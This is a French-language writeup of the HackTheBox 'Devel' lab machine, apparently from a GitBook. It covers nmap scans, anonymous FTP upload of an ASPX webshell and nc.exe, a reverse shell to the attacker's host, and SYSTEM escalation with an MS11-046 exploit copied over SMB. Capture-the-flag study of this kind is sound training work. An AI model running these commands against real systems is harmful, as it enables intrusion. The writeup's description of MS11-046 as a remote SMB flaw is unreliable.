---
description: >-
  Devel HackTheBox Easy Windows machine writeup covering SMB enumeration and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Devel HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Devel" %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2505).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2506).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.10.5 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2507).png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (2508).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p21,80 10.10.10.5 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2509).png" alt=""><figcaption></figcaption></figure>

## **Analyse des services**

### **Port 21 - FTP**

Le serveur FTP est accessible avec des identifiants anonymes. En explorant le répertoire FTP, nous découvrons trois fichiers :

* **`aspnet_client`**
* **`iisstart.htm`**
* **`welcome.png`**

<figure><img src="../../../.gitbook/assets/image (2510).png" alt=""><figcaption></figcaption></figure>

L’image **`welcome.png`** semble être une bannière standard.

<figure><img src="../../../.gitbook/assets/image (2511).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP:

Le serveur HTTP affiche une page contenant la même bannière que celle découverte sur le FTP. Cela suggère que le site web récupère ses fichiers directement depuis le serveur FTP.

<figure><img src="../../../.gitbook/assets/image (2512).png" alt=""><figcaption></figcaption></figure>

#### **Tests d’écriture sur le FTP**

En testant les permissions d’écriture sur le serveur FTP, nous confirmons qu’il est possible d’ajouter des fichiers avec la commande

```bash
put test.txt
```

<figure><img src="../../../.gitbook/assets/image (2515).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2514).png" alt=""><figcaption></figcaption></figure>

## **Exploitation - Reverse Shell via FTP**

### **Upload d’une Webshell ASPX**

Nous utilisons une webshell préexistante, **`cmd.aspx`**, provenant de SecLists :

```bash
locate cmd.aspx
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Ensuite, nous l’importons sur le serveur FTP :

```bash
ftp 10.10.10.5
anonymous
put aspx_cmd.aspx
```

Nous accédons à la webshell via le serveur HTTP et exécutons des commandes, par exemple :

```bash
ipconfig
```

<figure><img src="../../../.gitbook/assets/image (2516).png" alt=""><figcaption></figcaption></figure>

### **Upload du binaire `nc.exe` pour un reverse shell**

Nous téléchargeons **`nc.exe`** depuis SecLists :

```bash
locate nc.exe 
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Puis, nous l’ajoutons sur le serveur FTP :

```bash
ftp 10.10.10.5
anonymous
put nc.exe
```

À partir de la webshell, nous localisons le fichier **`nc.exe`** sur le serveur cible:

```powershell
dir /s C:\nc.exe
```

### **Mise en place du reverse shell**

<figure><img src="../../../.gitbook/assets/image (2517).png" alt=""><figcaption></figcaption></figure>

**Écoute sur le port 443 :**

Nous avons mis en place un listener avec `nc` pour écouter sur le port 443 :

```bash
rlwrap nc -nvlp 443
```

Depuis la machine cible, nous exécutons la commande suivante via la webshell :

```powershell
C:\inetpub\wwwroot\nc.exe -e cmd 10.10.14.26 443
```

<figure><img src="../../../.gitbook/assets/image (2518).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

### Kernel Explotation: <a href="#kernel-explotation" id="kernel-explotation"></a>

#### **Vérification des informations système**

Avec la commande **`systeminfo`**, nous identifions que la machine utilise **Windows 7 Enterprise**, ce qui ouvre la possibilité d'exploiter des vulnérabilités connues pour cette version.

```powershell
systeminfo
```

Le résultat nous indique que la machine utilise **Windows 7 Enterprise**, avec la version suivante :

```plaintext
OS VERSION: 6.1.7600 N/A Build 7600
```

<figure><img src="../../../.gitbook/assets/image (2523).png" alt=""><figcaption></figcaption></figure>

### **Exploitation Vulnerability** MS11-046 <a href="#exploitation-vulnerabilite-ms16-032" id="exploitation-vulnerabilite-ms16-032"></a>

Cela nous permet de savoir que la machine pourrait être vulnérable à certaines failles connues, telles que **MS11-046**, une vulnérabilité dans le service **Windows SMB**.

{% embed url="https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS11-046" %}

> La vulnérabilité **MS11-046** permet à un attaquant de s'exécuter à distance avec les privilèges **NT AUTHORITY\SYSTEM** via le service SMB. Pour exploiter cette vulnérabilité, nous allons transférer et exécuter un fichier malveillant sur la machine cible.

<figure><img src="../../../.gitbook/assets/image (2525).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2524).png" alt=""><figcaption></figcaption></figure>

### File Transfer Windows (smb) <a href="#file-transfer-windows" id="file-transfer-windows"></a>

> Nous utilisons **smbserver.py** pour partager un répertoire contenant le fichier exploit **ms11-046.exe**. Ce fichier est ensuite copié sur la machine cible.

```bash
smbserver.py share $(pwd) -smb2support
```

Depuis la machine cible, nous copions le fichier malveillant à l'aide de la commande SMB :

```powershell
copy \\10.10.14.26\share\ms11-046.exe ms11.exe
```

<figure><img src="../../../.gitbook/assets/image (2528).png" alt=""><figcaption></figcaption></figure>

**Exécution de l'exploit**

Une fois le fichier transféré, nous exécutons **ms11-046.exe** sur la machine cible pour exploiter la vulnérabilité et obtenir un shell avec les privilèges SYSTEM. Pour cela, nous utilisons la commande suivante :

```powershell
.\ms11.exe
```

<figure><img src="../../../.gitbook/assets/image (2529).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2531).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2530).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2532).png" alt="" width="563"><figcaption></figcaption></figure>
